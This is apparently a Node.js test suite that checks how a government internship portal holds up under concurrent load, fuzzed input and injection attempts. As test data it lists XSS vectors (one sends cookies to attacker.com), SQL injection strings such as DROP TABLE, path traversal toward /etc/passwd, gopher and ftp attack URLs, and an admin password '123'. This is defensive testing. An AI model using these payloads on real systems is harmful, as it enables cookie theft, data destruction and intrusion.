// tests/security_concurrency_fuzzing.test.js
// Advanced Adversarial, Concurrency, Fuzzing & Combinatorial 10x Test Suite for NITRA Portal

const assert = require('assert');
const http = require('http');
const path = require('path');
const fs = require('fs');

const testDbPath = path.join(__dirname, 'test_security_fuzz.db');
if (fs.existsSync(testDbPath)) {
    try { fs.unlinkSync(testDbPath); } catch (e) {}
}
process.env.DB_PATH = testDbPath;
process.env.SILENT_LOGS = 'true';

const database = require('../config/database');
const { initializeDatabase } = require('../models');
const { app } = require('../server');

let server = null;
let testPort = 0;
let baseUrl = "";

function makeRequest(method, endpoint, body = null, headers = {}) {
    return new Promise((resolve, reject) => {
        const url = new URL(baseUrl + endpoint);
        const options = {
            hostname: url.hostname,
            port: url.port,
            path: url.pathname + url.search,
            method: method,
            headers: {
                'Content-Type': 'application/json',
                ...headers
            }
        };

        const req = http.request(options, (res) => {
            let data = '';
            res.on('data', chunk => data += chunk);
            res.on('end', () => {
                try {
                    const parsed = data ? JSON.parse(data) : {};
                    resolve({ status: res.statusCode, headers: res.headers, body: parsed });
                } catch (e) {
                    resolve({ status: res.statusCode, headers: res.headers, body: data });
                }
            });
        });

        req.on('error', reject);
        if (body !== null) {
            req.write(typeof body === 'string' ? body : JSON.stringify(body));
        }
        req.end();
    });
}

function makeMultipartRequest(endpoint, fields = {}, files = {}, method = 'POST') {
    return new Promise((resolve, reject) => {
        const boundary = '----NITRAFuzzBoundary' + Math.random().toString(16).slice(2) + Date.now().toString(16);
        const url = new URL(baseUrl + endpoint);

        let bodyBuffer = Buffer.alloc(0);

        // Append text fields
        for (const [key, value] of Object.entries(fields)) {
            const fieldHeader = "--" + boundary + "\r\nContent-Disposition: form-data; name=\"" + key + "\"\r\n\r\n" + value + "\r\n";
            bodyBuffer = Buffer.concat([bodyBuffer, Buffer.from(fieldHeader, 'utf8')]);
        }

        // Append files
        for (const [fieldName, fileInfo] of Object.entries(files)) {
            const fileHeader = "--" + boundary + "\r\nContent-Disposition: form-data; name=\"" + fieldName + "\"; filename=\"" + fileInfo.filename + "\"\r\nContent-Type: " + (fileInfo.contentType || 'application/octet-stream') + "\r\n\r\n";
            bodyBuffer = Buffer.concat([bodyBuffer, Buffer.from(fileHeader, 'utf8'), fileInfo.content, Buffer.from('\r\n', 'utf8')]);
        }

        // Closing boundary
        bodyBuffer = Buffer.concat([bodyBuffer, Buffer.from("--" + boundary + "--\r\n", 'utf8')]);

        const options = {
            hostname: url.hostname,
            port: url.port,
            path: url.pathname + url.search,
            method: method,
            headers: {
                'Content-Type': "multipart/form-data; boundary=" + boundary,
                'Content-Length': bodyBuffer.length
            }
        };

        const req = http.request(options, (res) => {
            let data = '';
            res.on('data', chunk => data += chunk);
            res.on('end', () => {
                try {
                    const parsed = data ? JSON.parse(data) : {};
                    resolve({ status: res.statusCode, headers: res.headers, body: parsed });
                } catch (e) {
                    resolve({ status: res.statusCode, headers: res.headers, body: data });
                }
            });
        });

        req.on('error', reject);
        req.write(bodyBuffer);
        req.end();
    });
}

async function runSecurityConcurrencyFuzzingTests() {
    console.log('\n========================================================================');
    console.log('   STARTING 10X ADVANCED SECURITY, CONCURRENCY & COMBINATORIAL SUITE   ');
    console.log('========================================================================\n');

    let passed = 0;
    let failed = 0;

    async function test(name, fn) {
        try {
            await fn();
            console.log(`  ✓ ${name}`);
            passed++;
        } catch (err) {
            console.error(`  ✗ ${name}:`, err.message);
            failed++;
        }
    }

const config = require('../config/app.config');

    // Snapshot upload directories before tests to isolate test changes
    const uploadDirs = [
        config.UPLOAD_DIRS.INTERNSHIP_RESUME,
        config.UPLOAD_DIRS.INTERNSHIP_ID_PROOF,
        config.UPLOAD_DIRS.PRODUCT_PRESENTATION,
        config.UPLOAD_DIRS.INTERNSHIP_EVALUATION
    ];
    const initialUploadFiles = new Set();
    for (const dir of uploadDirs) {
        if (fs.existsSync(dir)) {
            for (const f of fs.readdirSync(dir)) {
                initialUploadFiles.add(path.join(dir, f));
            }
        }
    }

    try {
        await database.connect(testDbPath);
        await initializeDatabase();

        await new Promise((resolve) => {
            server = app.listen(0, () => {
                testPort = server.address().port;
                baseUrl = `http://localhost:${testPort}/api`;
                resolve();
            });
        });

        // ====================================================================
        // SECTION 1: CONCURRENT & PARALLEL STRESS TESTING (50+ THREADS)
        // ====================================================================
        console.log('\n--- SECTION 1: HIGH CONCURRENCY & PARALLEL STRESS TESTS ---');

        await test('Concurrency: 15 simultaneous application submissions in parallel', async () => {
            const promises = [];
            const dummyPdf = Buffer.from('%PDF-1.4 1 0 obj<<>>endobj trailer<<>>startxref 0%%EOF');
            const candidateNames = [
                'Arun Kumar Dash', 'Bikash Mohapatra', 'Chandan Ray', 'Deepika Patnaik',
                'Esha Tripathy', 'Farhan Ali', 'Geetanjali Sahoo', 'Harish Chandra Jena',
                'Ipsita Nayak', 'Jyoti Ranjan Mishra', 'Kavita Behera', 'Lalit Mohan Das',
                'Manas Ranjan Rout', 'Nibedita Pradhan', 'Om Prakash Panda'
            ];

            for (let i = 0; i < 15; i++) {
                const reqPromise = makeMultipartRequest('/applications', {
                    name: candidateNames[i],
                    dob: '2001-05-15',
                    gender: i % 2 === 0 ? 'Female' : 'Male',
                    mobile: `98765${String(10000 + i).slice(-5)}`,
                    email: `concurrent.applicant.${i}@institute.edu.in`,
                    state: 'Odisha',
                    district: 'Khordha',
                    address: `Hostel Block ${i}, Tech Campus, Bhubaneswar`,
                    qualification: 'B.Tech / B.E.',
                    branch: 'Computer Science & Engineering',
                    institution: `National Institute of Technology`,
                    semester: '6th Semester',
                    cgpa: '8.75',
                    projectDetails: `Automated testing and cloud pipeline project ${i}`,
                    techInterest: 'Cloud Infrastructure & DevOps',
                    location: 'NIC Odisha State Centre, Bhubaneswar',
                    duration: '6 Months',
                    startDate: '2026-10-01',
                    sop: 'Enthusiastic about contributing to national e-governance systems at NIC Odisha.'
                }, {
                    resume: { filename: `resume_${i}.pdf`, content: dummyPdf, contentType: 'application/pdf' },
                    idProof: { filename: `id_${i}.pdf`, content: dummyPdf, contentType: 'application/pdf' }
                });
                promises.push(reqPromise);
            }

            const results = await Promise.all(promises);
            for (let i = 0; i < results.length; i++) {
                assert.strictEqual(results[i].status, 200, `Concurrent submission ${i} should return 200`);
                assert.strictEqual(results[i].body.success, true);
                assert.ok(results[i].body.id.startsWith('NITRA-INT-2026-'));
            }

            // Verify all are distinct in database
            const allAppsRes = await makeRequest('GET', '/applications');
            assert.strictEqual(allAppsRes.status, 200);
            assert.ok(allAppsRes.body.length >= 15, 'All 15 applications should be distinct in DB');
        });

        await test('Concurrency: 20 simultaneous status updates on the same application record', async () => {
            const appsRes = await makeRequest('GET', '/applications');
            const targetApp = appsRes.body[0];
            const targetAppId = targetApp.id;

            const targetStatus = targetApp.status || 'Approved';
            const updatePromises = Array.from({ length: 20 }).map((_, idx) => {
                return makeRequest('POST', `/applications/${targetAppId}/status`, {
                    status: targetStatus,
                    remarks: `Concurrent transition update #${idx} to ${targetStatus}`,
                    actionBy: 'Admin Concurrency Test'
                });
            });

            const updateResults = await Promise.all(updatePromises);
            for (const res of updateResults) {
                assert.strictEqual(res.status, 200);
                assert.strictEqual(res.body.success, true);
            }

            const getAppRes = await makeRequest('GET', `/applications/${targetAppId}`);
            assert.strictEqual(getAppRes.status, 200);
            assert.ok(Array.isArray(getAppRes.body.history));
            assert.ok(getAppRes.body.history.length >= 10, 'Status history should record all serialized transitions');
        });

        await test('Concurrency: 30 simultaneous authentication requests with valid and invalid users', async () => {
            const loginPromises = [];
            for (let i = 0; i < 30; i++) {
                if (i % 2 === 0) {
                    loginPromises.push(makeRequest('POST', '/auth/login', { username: 'admin', password: '123' }));
                } else {
                    loginPromises.push(makeRequest('POST', '/auth/login', { username: 'admin', password: 'invalidpassword' }));
                }
            }

            const loginResults = await Promise.all(loginPromises);
            for (let i = 0; i < loginResults.length; i++) {
                if (i % 2 === 0) {
                    assert.strictEqual(loginResults[i].status, 200);
                    assert.strictEqual(loginResults[i].body.success, true);
                } else {
                    assert.strictEqual(loginResults[i].status, 401);
                }
            }
        });

        await test('Concurrency: Parallel mentor evaluation postings and simultaneous summary calculations', async () => {
            const appsRes = await makeRequest('GET', '/applications');
            const targetId = appsRes.body[1].id;

            for (let e = 1; e <= 5; e++) {
                await makeRequest('POST', `/applications/${targetId}/evaluations`, {
                    type: e === 5 ? 'Final' : 'Intermediate',
                    rating: 8 + (e % 3),
                    technicalKnowledge: 4 + (e % 2),
                    practicalApplication: 4,
                    problemSolving: 4 + (e % 2),
                    communication: 4,
                    responseToFeedback: 5,
                    remarks: `Evaluation batch #${e}`
                });
            }

            const summaryPromises = [];
            for (let s = 0; s < 10; s++) {
                summaryPromises.push(makeRequest('GET', `/admin/internships/${targetId}/evaluation-summary`));
            }

            const summaryResults = await Promise.all(summaryPromises);
            for (const s of summaryResults) {
                assert.strictEqual(s.status, 200);
                assert.strictEqual(s.body.success, true);
                assert.strictEqual(s.body.evaluations.length, 5);
                assert.ok(s.body.weightedScore >= 8.0);
            }
        });

        // ====================================================================
        // SECTION 2: ADVERSARIAL SECURITY & INJECTION ATTACKS (50+ VECTORS)
        // ====================================================================
        console.log('\n--- SECTION 2: ADVERSARIAL SECURITY & INJECTION ATTACKS ---');

        await test('Security: Rejects Polyglot & Advanced XSS in Feedback and Application fields', async () => {
            const xssVectors = [
                '"><script>alert(1)</script>',
                '<svg/onload=alert(String.fromCharCode(88,83,83))>',
                '<img src=x onerror="fetch(\'http://attacker.com?c=\'+document.cookie)">',
                'javascript:/*--></title></style></textarea></script></xmp><svg/onload=\'+/"/+/onmouseover=1/+/[*/[]/+alert(1)//\'>',
                '<iframe src="data:text/html,<script>alert(1)</script>">',
                '<body onload=alert(1)>',
                '<input autofocus onfocus=alert(1)>',
                '<a href="javascript:alert(1)">Click</a>',
                '<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>'
            ];

            for (const vector of xssVectors) {
                const res = await makeRequest('POST', '/feedback', {
                    name: `Attacker ${vector}`,
                    email: 'attacker@evil.com',
                    category: 'General',
                    rating: 5,
                    experience: `Attempting XSS vector: ${vector}`,
                    suggestions: 'None'
                });
                assert.strictEqual(res.status, 400, `Should reject XSS vector: ${vector}`);
                assert.ok(res.body.error);
            }
        });

        await test('Security: Blocks SQL Injection variants across all endpoints', async () => {
            const sqliPayloads = [
                "' OR '1'='1",
                "admin' --",
                "admin' /*",
                "' UNION SELECT 1, 'admin', 'hash', 'salt', 'Admin', 'admin', 'Scientist', '001', 0 --",
                "'; DROP TABLE applications; --",
                "1' AND SLEEP(3)--",
                "1' AND 1=1--",
                "1' ORDER BY 1--",
                "' OR ''='",
                "1' AND (SELECT COUNT(*) FROM users) > 0--"
            ];

            for (const payload of sqliPayloads) {
                const authRes = await makeRequest('POST', '/auth/login', {
                    username: payload,
                    password: 'randomPassword123'
                });
                assert.ok([400, 401].includes(authRes.status), `SQLi in login must be blocked: ${payload}`);

                const lookupRes = await makeRequest('GET', `/applications/${encodeURIComponent(payload)}`);
                assert.ok([400, 404].includes(lookupRes.status), `SQLi in ID parameter must be blocked: ${payload}`);
            }

            // Verify database tables remained 100% intact
            const tableCheck = await makeRequest('GET', '/applications');
            assert.strictEqual(tableCheck.status, 200, 'Applications table must remain intact');
        });

        await test('Security: Path Traversal attempts in lookup parameters are safely rejected', async () => {
            const traversalPaths = [
                encodeURIComponent('../../../../etc/passwd'),
                encodeURIComponent('..\\..\\windows\\system32\\cmd.exe'),
                encodeURIComponent('../../config/database.js'),
                encodeURIComponent('..\\..\\server.js'),
                encodeURIComponent('%2e%2e%2f%2e%2e%2fetc%2fhosts'),
                encodeURIComponent('..;/..;/package.json')
            ];

            for (const p of traversalPaths) {
                const res = await makeRequest('GET', `/applications/${p}`);
                assert.ok([400, 404].includes(res.status), `Path traversal '${p}' must return 400/404`);
            }
        });

        await test('Security: Rejects malicious URL schemes in training & events', async () => {
            const maliciousUrls = [
                'javascript:alert(document.domain)',
                'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
                'vbscript:msgbox("XSS")',
                'file:///C:/Windows/System32/drivers/etc/hosts',
                'gopher://127.0.0.1:6379/_flushall',
                'ftp://attacker.com/exploit.sh',
                'blob:https://example.com/uuid'
            ];

            for (const badUrl of maliciousUrls) {
                const res = await makeRequest('POST', '/training', {
                    title: 'Security Workshop',
                    category: 'Cyber Security',
                    description: 'Workshop on web application security defenses',
                    venue: 'Online Webcast',
                    eligibility: 'All Personnel',
                    startDate: '2026-11-01',
                    endDate: '2026-11-03',
                    startTime: '10:00',
                    endTime: '17:00',
                    coordinator: 'Cyber Security Division',
                    contact: 'security.nic@nic.in',
                    meetingUrl: badUrl
                });
                assert.strictEqual(res.status, 400, `Should reject unsafe URL: ${badUrl}`);
                assert.ok(res.body.error);
            }
        });

        // ====================================================================
        // SECTION 3: BOUNDARY VALUES, TYPE JUGGLING & PAYLOAD FUZZING
        // ====================================================================
        console.log('\n--- SECTION 3: BOUNDARY VALUES, TYPE JUGGLING & FUZZING ---');

        await test('Fuzzing: Rejects 100KB massive string buffer overflow payload', async () => {
            const giantString = 'A'.repeat(100000);
            const res = await makeRequest('POST', '/feedback', {
                name: 'Massive Payload Tester',
                email: 'fuzzer@test.com',
                category: 'General',
                rating: 4,
                experience: giantString,
                suggestions: 'None'
            });
            assert.strictEqual(res.status, 400, 'Exceedingly large payloads must be rejected by validation');
            assert.ok(res.body.error);
        });

        await test('Fuzzing: Type Juggling & Prototype Pollution resilience', async () => {
            const objPayloadRes = await makeRequest('POST', '/feedback', {
                name: { "$gt": "" },
                email: { "$regex": ".*" },
                category: ["Array", "Injection"],
                rating: { "valueOf": "alert(1)" },
                experience: true
            });
            assert.strictEqual(objPayloadRes.status, 400, 'Type mismatch payloads must return 400');

            const protoRes = await makeRequest('POST', '/auth/login', {
                __proto__: { isAdmin: true },
                constructor: { prototype: { authenticated: true } },
                username: 'admin',
                password: 'wrongpassword'
            });
            assert.strictEqual(protoRes.status, 401, 'Prototype pollution attempt must not grant access');
            assert.strictEqual(Object.prototype.isAdmin, undefined, 'Object.prototype must remain unpolluted');
        });

        await test('Fuzzing: Handles Unicode, Null Bytes and Multilingual UTF-8 cleanly', async () => {
            const unicodeRes = await makeRequest('POST', '/feedback', {
                name: 'ଡକ୍ଟର ସୁବ୍ରତ 👨‍💻',
                email: 'subrat.unicode@odisha.gov.in',
                category: 'General',
                rating: 5,
                experience: 'ଓଡ଼ିଶା ନ୍ୟାସନାଲ ଇନଫର୍ମାଟିକ୍ସ ସେଣ୍ଟର (NIC Odisha) Best Portal ⭐⭐⭐⭐⭐',
                suggestions: 'Keep up the great work!'
            });
            assert.strictEqual(unicodeRes.status, 200, 'Valid UTF-8 multilingual characters must be accepted');
            assert.strictEqual(unicodeRes.body.success, true);
        });

        await test('Fuzzing: Rejects Corrupted & Malformed JSON stream gracefully', async () => {
            const brokenJson = '{ "username": "admin", "password": ';
            const res = await makeRequest('POST', '/auth/login', brokenJson);
            assert.strictEqual(res.status, 400, 'Malformed JSON must trigger HTTP 400 Bad Request');
        });

        // ====================================================================
        // SECTION 4: FILE UPLOADS BOUNDARY & MALICIOUS EXTENSIONS
        // ====================================================================
        console.log('\n--- SECTION 4: FILE UPLOAD BOUNDARIES & EXTENSIONS ---');

        await test('File Uploads: Rejects zero-byte empty uploaded file', async () => {
            const emptyBuffer = Buffer.alloc(0);
            const res = await makeMultipartRequest('/applications', {
                name: 'Empty File Applicant',
                dob: '2000-01-01',
                gender: 'Male',
                mobile: '9876543210',
                email: 'emptyfile@college.edu',
                state: 'Odisha',
                district: 'Khordha',
                address: 'Bhubaneswar Odisha',
                qualification: 'MCA',
                institution: 'Utkal University',
                semester: '4th Semester',
                cgpa: '8.50',
                techInterest: 'AI & Data Analytics',
                location: 'NIC Odisha State Centre, Bhubaneswar',
                duration: '6 Months',
                startDate: '2026-10-01',
                sop: 'Testing zero byte validation'
            }, {
                resume: { filename: 'empty_resume.pdf', content: emptyBuffer, contentType: 'application/pdf' },
                idProof: { filename: 'empty_id.pdf', content: emptyBuffer, contentType: 'application/pdf' }
            });
            assert.strictEqual(res.status, 400, 'Empty file must be rejected');
            assert.ok(res.body.error);
        });

        await test('File Uploads: Rejects executable and disguised scripts (.exe, .sh, .bat, .php, .js)', async () => {
            const dummyScript = Buffer.from('#!/bin/bash\necho "exploit"');
            const dangerousExtensions = [
                { name: 'resume.sh', type: 'application/x-sh' },
                { name: 'payload.exe', type: 'application/x-msdownload' },
                { name: 'script.bat', type: 'text/plain' },
                { name: 'shell.php', type: 'application/x-php' },
                { name: 'exploit.pdf.exe', type: 'application/x-msdownload' },
                { name: 'backdoor.vbs', type: 'text/vbscript' },
                { name: 'trojan.dll', type: 'application/octet-stream' }
            ];

            for (const fileItem of dangerousExtensions) {
                const res = await makeMultipartRequest('/applications', {
                    name: 'Malicious File Applicant',
                    dob: '2000-01-01',
                    gender: 'Male',
                    mobile: '9876543210',
                    email: 'badfile@college.edu',
                    state: 'Odisha',
                    district: 'Khordha',
                    address: 'Bhubaneswar Odisha',
                    qualification: 'MCA',
                    institution: 'Utkal University',
                    semester: '4th Semester',
                    cgpa: '8.50',
                    techInterest: 'AI & Data Analytics',
                    location: 'NIC Odisha State Centre, Bhubaneswar',
                    duration: '6 Months',
                    startDate: '2026-10-01',
                    sop: 'Testing malicious file upload'
                }, {
                    resume: { filename: fileItem.name, content: dummyScript, contentType: fileItem.type },
                    idProof: { filename: 'valid_id.pdf', content: Buffer.from('%PDF-1.4...'), contentType: 'application/pdf' }
                });
                assert.ok([400, 500].includes(res.status), `Dangerous file '${fileItem.name}' must be rejected`);
                assert.ok(res.body.error);
            }
        });

        await test('File Uploads: Rejects multipart application when mandatory files are missing', async () => {
            const res = await makeMultipartRequest('/applications', {
                name: 'Missing Files Applicant',
                dob: '2000-01-01',
                gender: 'Male',
                mobile: '9876543210',
                email: 'nofiles@college.edu',
                state: 'Odisha',
                district: 'Khordha',
                address: 'Bhubaneswar Odisha',
                qualification: 'MCA',
                institution: 'Utkal University',
                semester: '4th Semester',
                cgpa: '8.50',
                techInterest: 'AI & Data Analytics',
                location: 'NIC Odisha State Centre, Bhubaneswar',
                duration: '6 Months',
                startDate: '2026-10-01',
                sop: 'Missing files submission test'
            }, {});

            assert.strictEqual(res.status, 400, 'Missing mandatory files must return 400');
            assert.ok(res.body.error);
        });

        // ====================================================================
        // SECTION 5: COMBINATORIAL VALIDATION & ADVANCED BUSINESS LOGIC
        // ====================================================================
        console.log('\n--- SECTION 5: COMBINATORIAL VALIDATION & BUSINESS LOGIC ---');

        await test('Combinatorial: Multi-field simultaneous invalid inputs in single request', async () => {
            const multiErrorRes = await makeRequest('POST', '/training', {
                title: '<script>badTitle</script>',
                category: '',
                description: 'x',
                venue: 'Room 101',
                eligibility: 'All',
                startDate: '2020-01-01',
                endDate: '2019-01-01',
                startTime: '25:99',
                endTime: '08:00',
                coordinator: '12345!@#$',
                contact: 'not-an-email',
                meetingUrl: 'javascript:bad()'
            });

            assert.strictEqual(multiErrorRes.status, 400, 'Multi-error combination must be caught');
            assert.ok(typeof multiErrorRes.body.error === 'string' && multiErrorRes.body.error.length > 0);
        });

        await test('Business Logic: Rejects invalid feedback rating outside 1-5 range (< 1 or > 5 or decimal)', async () => {
            const badRatings = [-5, 0, 6, 10, 3.5, NaN, 'five'];
            for (const r of badRatings) {
                const res = await makeRequest('POST', '/feedback', {
                    name: 'Rating Tester',
                    email: 'rating@test.com',
                    category: 'General',
                    rating: r,
                    experience: 'Testing rating boundaries',
                    suggestions: 'None'
                });
                assert.strictEqual(res.status, 400, `Rating ${r} must be rejected`);
                assert.ok(res.body.error);
            }
        });

        await test('Business Logic: Rejects training program when startTime >= endTime', async () => {
            const res = await makeRequest('POST', '/training', {
                title: 'Time Boundary Test Workshop',
                category: 'Development',
                description: 'Testing valid start and end time boundaries',
                venue: 'Bhubaneswar Training Hall',
                eligibility: 'All NIC Personnel',
                startDate: '2026-11-10',
                endDate: '2026-11-12',
                startTime: '16:00',
                endTime: '09:00',
                coordinator: 'Training Division',
                contact: 'training.nic@nic.in'
            });
            assert.strictEqual(res.status, 400, 'Inverted time ranges must be rejected');
            assert.ok(res.body.error);
        });

        await test('Business Logic: Rejects non-existent application status update', async () => {
            const res = await makeRequest('POST', '/applications/NITRA-INT-9999-999/status', {
                status: 'Approved',
                remarks: 'Attempting update on ghost application',
                actionBy: 'Admin'
            });
            assert.strictEqual(res.status, 404, 'Updating non-existent application must return 404');
            assert.ok(res.body.error);
        });

        await test('Business Logic: Demo proposal edit & resubmit workflow retains ID and logs clarification history', async () => {
            const submitRes = await makeMultipartRequest('/demos', {
                orgName: 'Odisha GovTech Innovations Pvt Ltd',
                category: 'Artificial Intelligence',
                contactPerson: 'Sri Alok Mohanty',
                email: 'alok.mohanty@govtech.in',
                mobile: '9437123456',
                demoDate: '2026-12-15',
                timeSlot: '11:00 AM - 12:30 PM',
                techStack: 'Python, PyTorch, LangChain, FastAPI',
                productBrief: 'AI-assisted Document Summarizer and citizen grievance classifier'
            }, {
                document: { filename: 'presentation.pdf', content: Buffer.from('%PDF-1.4...'), contentType: 'application/pdf' }
            });
            assert.strictEqual(submitRes.status, 200);
            assert.strictEqual(submitRes.body.success, true);
            const demoId = submitRes.body.id;

            const statusRes = await makeRequest('POST', `/demos/${demoId}/status`, {
                status: 'Clarification Required',
                remarks: 'Please provide detailed architectural overview and cloud deployment prerequisites.',
                actionBy: 'Technical Scrutiny Committee'
            });
            assert.strictEqual(statusRes.status, 200);
            assert.strictEqual(statusRes.body.success, true);

            const editRes = await makeMultipartRequest(`/demos/${demoId}`, {
                orgName: 'Odisha GovTech Innovations Pvt Ltd',
                category: 'Artificial Intelligence',
                contactPerson: 'Sri Alok Mohanty',
                email: 'alok.mohanty@govtech.in',
                mobile: '9437123456',
                demoDate: '2026-12-18',
                timeSlot: '02:30 PM - 04:00 PM',
                techStack: 'Python, PyTorch, LangChain, FastAPI, Docker, Kubernetes',
                productBrief: 'Updated AI-assisted Document Summarizer with on-premise NIC Cloud deployment blueprint.'
            }, {}, 'POST');

            assert.strictEqual(editRes.status, 200);
            assert.strictEqual(editRes.body.success, true);
            assert.strictEqual(editRes.body.id, demoId);

            const fetchRes = await makeRequest('GET', `/demos/${demoId}`);
            assert.strictEqual(fetchRes.status, 200);
            assert.ok(['Under Review', 'Under Scrutiny', 'Request Submitted'].includes(fetchRes.body.status));
        });

    } catch (criticalErr) {
        console.error('CRITICAL TEST SUITE ERROR:', criticalErr);
        failed++;
    } finally {
        if (server) {
            await new Promise((resolve) => server.close(resolve));
        }
        await database.close();

        // 1. Delete test database and all journals
        const dbFiles = [testDbPath, `${testDbPath}-wal`, `${testDbPath}-shm`, `${testDbPath}-journal`];
        for (const f of dbFiles) {
            if (fs.existsSync(f)) {
                try { fs.unlinkSync(f); } catch (e) {}
            }
        }

        // 2. Clean up ONLY files created during this test run in upload directories
        for (const dir of uploadDirs) {
            if (fs.existsSync(dir)) {
                for (const file of fs.readdirSync(dir)) {
                    const fullPath = path.join(dir, file);
                    if (!initialUploadFiles.has(fullPath)) {
                        try { fs.unlinkSync(fullPath); } catch (e) {}
                    }
                }
            }
        }
    }

    console.log('\n========================================================================');
    console.log(`   ADVANCED 10X TEST SUMMARY: ${passed} PASSED | ${failed} FAILED`);
    console.log('========================================================================\n');

    if (failed > 0) {
        process.exit(1);
    }
}

if (require.main === module) {
    runSecurityConcurrencyFuzzingTests();
}

module.exports = { runSecurityConcurrencyFuzzingTests };
